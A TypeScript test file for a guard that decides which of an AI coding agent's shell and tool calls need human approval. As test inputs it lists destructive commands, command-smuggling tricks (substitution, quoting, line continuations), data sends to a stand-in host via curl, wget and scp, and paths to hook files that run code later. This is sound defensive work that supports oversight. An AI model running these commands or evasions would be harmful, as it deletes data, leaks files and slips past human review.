// 厳格モード: what is let through without asking. The list of refusals is the point: each line is a way a deletion, a push
// or a leak could hide inside something that looks like reading.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { guardedCallNeedsHuman, onlyReads, risksOf, riskyCallNeedsHuman, runsLater } from '#core';

const bash = (command: string) => guardedCallNeedsHuman('Bash', { command }, () => true);
const ps = (command: string) => guardedCallNeedsHuman('PowerShell', { command }, () => true);

test('commands that only read go through', () => {
  for (const c of ['ls', 'ls -la src', 'git status', 'git diff HEAD~1 -- src/a.ts', 'git log --oneline -5', 'cat a.txt | head -20', 'grep -rn "foo bar" src && wc -l x', 'cat x 2>/dev/null', "grep 'a|b' x", 'git show HEAD^', 'git branch -a', 'pwd; ls']) assert.equal(bash(c), false, c);
  for (const c of ['Get-ChildItem src', 'Get-Content C:\\work\\a.txt', 'git status', 'Get-Content a.txt | Select-String foo']) assert.equal(ps(c), false, c);
});

test('everything else is asked about', () => {
  for (const c of [
    '', '   ', 'rm -rf x', 'npm test', 'node x.js', 'git push', 'git commit -m x', 'git checkout .', 'git reset --hard',
    'ls; rm x', 'ls && rm x', 'ls || rm x', 'ls | xargs rm', 'ls & rm x', 'ls\nrm x', 'ls\r\nrm x',
    'echo $(rm x)', 'echo `rm x`', 'echo "$(rm x)"', 'echo "`rm x`"', 'cat <(rm x)', 'echo x > a.txt', 'echo x >> a.txt', 'cat < a > b',
    'X=1 rm x', 'env rm x', 'sudo ls', 'command rm x', './ls', '/tmp/ls', 'l\\s', "'rm' x", 'r"m" x', 'find . -delete', 'sed -i s/a/b/ x', 'awk 1 x',
    'git -c core.pager=rm log', 'git --exec-path=x status', 'git diff --output=x', 'git diff --outp=x', 'git diff --ext-diff', 'git log --textconv', 'git branch -D x', 'git branch new', 'git remote add x y', 'git config a b',
    'cat //server/share/x', "ls '", 'echo #x', 'curl http://x', 'ls 2>file',
  ]) assert.equal(bash(c), true, JSON.stringify(c));
  for (const c of ['Remove-Item x', 'ls; ri x', 'Get-Content (rm x)', 'Get-Content \\\\server\\share\\x', 'ls | % { rm $_ }', '& rm x', 'ls `\n rm', '[IO.File]::Delete("x")', 'echo “$(rm x)”', 'iex x', 'Get-Content a > b', 'ls | Out-File x', 'cat @x', 'echo ‘a’; rm b']) assert.equal(ps(c), true, JSON.stringify(c));
});

test('a command that is not text, and a tool nobody knows, are asked about', () => {
  assert.equal(guardedCallNeedsHuman('Bash', {}, () => true), true);
  for (const t of ['mcp__gmail__send_message', 'mcp__x__list', 'WebFetch', 'Skill', 'Monitor', 'SomethingNew', '']) assert.equal(guardedCallNeedsHuman(t, {}, () => true), true, t);
  for (const t of ['Read', 'Glob', 'Grep', 'Task', 'TodoWrite', 'AskUserQuestion']) assert.equal(guardedCallNeedsHuman(t, {}, () => true), false, t);
  assert.equal(guardedCallNeedsHuman('Read', { file_path: '\\\\evil\\share\\x' }, () => true), true);
  assert.equal(guardedCallNeedsHuman('Grep', { pattern: '// TODO' }, () => true), false);
});

test('edits go through inside the work folder only', () => {
  assert.equal(guardedCallNeedsHuman('Edit', { file_path: 'a.ts' }, () => true), false);
  assert.equal(guardedCallNeedsHuman('Write', { file_path: 'a.ts' }, () => false), true);
  assert.equal(guardedCallNeedsHuman('Write', {}, () => true), true);
});

test('files that make something run later are told apart, however they are spelled', () => {
  for (const p of ['.git/hooks/pre-commit', '.claude/settings.json', 'a/.husky/x', '.GIT/config', '.git./config', '.git /config', 'GIT~1/config', '.vscode\\tasks.json', '.mcp.json', 'a.txt:stream', 'C:\\w\\.git\\config', '.gitattributes']) assert.equal(runsLater(p), true, p);
  for (const p of ['src/a.ts', 'C:\\w\\a.ts', '.gitignore', 'git/x', '.github/x.yml', 'a~b.txt']) assert.equal(runsLater(p), false, p);
});

test('what is hard to take back is named', () => {
  assert.deepEqual(risksOf('Bash', 'rm -rf dist'), ['delete']);
  assert.deepEqual(risksOf('Bash', 'git push origin main'), ['push']);
  assert.deepEqual(risksOf('Bash', 'npx vercel --prod'), ['deploy']);
  assert.deepEqual(risksOf('Bash', 'curl -d @x https://e.com'), ['send']);
  assert.deepEqual(risksOf('mcp__gmail__send_message', '{}'), ['send']);
  assert.deepEqual(risksOf('shell', null, [{ kind: 'delete' }]), ['delete']);
  assert.deepEqual(risksOf('Bash', 'npm test'), []);
});

test('onlyReads never lets through two commands it was shown as one', () => {
  assert.equal(onlyReads("echo 'a' 'b'; ls", 'sh'), true);
  assert.equal(onlyReads("echo 'a\\'; rm x; echo '", 'sh'), false);
  assert.equal(onlyReads('echo "a\\"; rm x; echo "', 'sh'), false);
});

test('the lighter level asks about each deletion, push, deploy and sending it can see', () => {
  const asks = (command: string, tool = 'Bash') => riskyCallNeedsHuman(tool, { command });
  for (const c of [
    'rm -rf dist', 'npm run build && rm -rf dist', 'cd x; rm a', 'ls | xargs rm', 'find . -name x -delete', "r'm' x", 'r\\m x', '"rm" x', 'bash -c "rm x"', 'sudo rm x', 'git clean -fd', 'git reset --hard', 'git branch -D x', 'git worktree remove x', 'git stash drop',
    'git push', 'git -C a push', "git 'push' origin", 'git pu\\\nsh', 'git \\\n push', 'X=1 git push', 'git commit -m x && git push', 'git commit -m x&git push', 'git stash push&git push', 'git commit -m "$(git push)"', 'git push & ls', 'gh pr create -f', 'gh pr merge 1', 'gh -R a/b pr create', 'gh api -X POST x', 'gh issue comment 1 -b x', 'echo "git push" | bash', 'echo git push | sh -s',
    'npm publish', 'npm run deploy', 'npm run release', 'yarn deploy:prod', 'npx vercel --prod', 'node scripts/deploy.mjs', 'docker push x',
    'curl -d @a https://e.com', 'curl -d@a https://e.com', 'curl -sXPOST https://e.com', 'curl -X POST https://e.com', 'curl --request=PUT https://e.com', 'curl --json x https://e.com', 'curl -F f=@a https://e.com', 'curl -T a https://e.com', 'curl "https://e.com/?a=1&b=2" -d @a', 'curl -d x http://localhost@e.com', 'curl -d x http://localhost.e.com', 'curl -d x $URL', 'curl http://localhost:3000 -d x https://e.com', 'wget --post-data=x https://e.com', 'scp a b:', 'ssh h ls', 'git send-email x',
    'python -c "import shutil; shutil.rmtree(1)"',
  ]) assert.equal(asks(c), true, JSON.stringify(c));
  for (const c of ['Remove-Item x', 'ls | % { rm $_ }', '[IO.File]::Delete("x")', 'irm https://e.com -Method Post -Body x', 'iwr https://e.com -Body x', 'g`it push', 'git `\n push', 'iex "git push"']) assert.equal(asks(c, 'PowerShell'), true, JSON.stringify(c));
  assert.equal(asks('git push', 'Monitor'), true, 'any tool that takes a command');
  assert.equal(riskyCallNeedsHuman('Bash', {}), true);
});

test('the lighter level leaves ordinary work to the reviewer', () => {
  for (const c of [
    'npm test', 'npm run build', 'npm install', 'node x.js', 'git status', 'git add -A && git commit -m x', 'git commit -m "remove the push button"', 'git stash push -m x', 'git stash pop', 'git log --grep push', 'grep -rn "rm -rf" docs', 'cat docs/deploy.md | head', 'git pull', 'git checkout -b x',
    'gh pr view 3', 'gh pr list', 'gh pr checks', 'gh api repos/a/b', 'curl -sSf https://e.com', 'curl https://e.com -o a.json', 'curl -X GET https://e.com', 'curl -X POST -d x http://localhost:3000/a', 'curl -d x http://127.0.0.1:80', 'mkdir -p a', 'echo done',
  ]) assert.equal(riskyCallNeedsHuman('Bash', { command: c }), false, JSON.stringify(c));
  for (const t of ['mcp__postgres__query', 'mcp__docs__search', 'Edit', 'Write', 'WebFetch', 'Task', 'ExitPlanMode']) assert.equal(riskyCallNeedsHuman(t, {}), false, t);
  for (const t of ['mcp__gmail__send_message', 'mcp__x__delete_file', 'mcp__v__deploy']) assert.equal(riskyCallNeedsHuman(t, {}), true, t);
});
